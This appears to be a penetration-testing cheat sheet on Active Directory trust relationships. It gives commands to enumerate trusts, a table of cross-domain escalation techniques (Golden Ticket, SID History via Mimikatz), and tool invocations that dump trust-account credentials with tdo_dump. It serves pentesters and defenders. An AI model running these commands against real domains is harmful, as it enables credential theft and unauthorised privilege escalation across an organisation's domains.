# Trust - Relationship

- One-way
    - Domain B trusts A
    - Users in Domain A can access resources in Domain B
    - Users in Domain B cannot access resources in Domain A
- Two-way
    - Domain A trusts Domain B
    - Domain B trusts Domain A
    - Authentication requests can be passed between the two domains in both directions

## Enumerate trusts between domains

- Native `nltest` binary

  ```powershell
  nltest /trusted_domains
  ```

- PowerShell `GetAllTrustRelationships`

  ```powershell
  ([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetAllTrustRelationships()

  SourceName          TargetName                    TrustType      TrustDirection
  ----------          ----------                    ---------      --------------
  domainA.local      domainB.local                  TreeRoot       Bidirectional
  ```

- [Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec) module `enum_trusts`

  ```powershell
  nxc ldap <ip> -u <user> -p <pass> -M enum_trusts 
  ```

## Exploit trusts between domains

:warning: Require a Domain-Admin level access to the current domain.

| Source   | Target   | Technique to use                                          | Trust relationship                     |
| -------- | -------- | --------------------------------------------------------- | -------------------------------------- |
| Root     | Child    | Golden Ticket + Enterprise Admin group (Mimikatz /groups) | Inter Realm (2-way)                    |
| Child    | Child    | SID History exploitation (Mimikatz /sids)                 | Inter Realm Parent-Child (2-way)       |
| Child    | Root     | SID History exploitation (Mimikatz /sids)                 | Inter Realm Tree-Root (2-way)          |
| Forest A | Forest B | PrinterBug + Unconstrained delegation ?                   | Inter Realm Forest or External (2-way) |

## Trusted Domain Object

The account used for maintaining the trust between domains can be extracted with [tdo_dump](https://github.com/AlmondOffSec/tdo_dump), from the trusting domain and used to authenticate on the trusted domain.

- [AlmondOffSec/tdo_dump](https://github.com/AlmondOffSec/tdo_dump) - Proof-of-Concept tool to dump trusted domain objects

Requirements:

- Trusted domain object GUID

  ```ps1
  python3 pywerview.py get-adobject -u user -p 'Password123!' -w domain.lab -t trustobj.domain.lab -a 'CN=Configuration,DC=domain,DC=lab' --custom-filter '(&(name=NTDS Settings))' --attributes objectguid distinguishedname
  objectguid:              {79a82840-4173-4402-8202-77c27639f2f2}
  ```

- ntDSDSA GUID

  ```ps1
  python3 pywerview.py get-netdomaintrust -u user -p 'Password123!' -w domain.lab -t trustobj.
  objectguid:             {d0547ff6-8f3f-462c-9f2d-11c427320691}
  ```

```ps1
python dump_tdo.py -u Administrator -d domain.lab -t trustobj.domain.lab --hashes <HASH> --tdo-guid d0547ff6-8f3f-462c-9f2d-11c427320691  --dsa-guid 79a82840-4173-4402-8202-77c27639f2f2 --debug
```

:warning: TDO account cannot use NTLM authentication, only Kerberos.

## References

- [Carlos Garcia - Rooted2019 - Pentesting Active Directory Forests public.pdf](https://www.dropbox.com/s/ilzjtlo0vbyu1u0/Carlos%20Garcia%20-%20Rooted2019%20-%20Pentesting%20Active%20Directory%20Forests%20public.pdf?dl=0)
- [External Trusts Are Evil - 14 March 2023 - Charlie Clark (@exploitph)](https://exploit.ph/external-trusts-are-evil.html)
- [Training - Attacking and Defending Active Directory Lab - Altered Security](https://www.alteredsecurity.com/adlab)
- [Trust no one: are one-way trusts really one way? - lowercase_drm - March 2026](https://offsec.almond.consulting/trust-no-one_are-one-way-trusts-really-one-way.html)
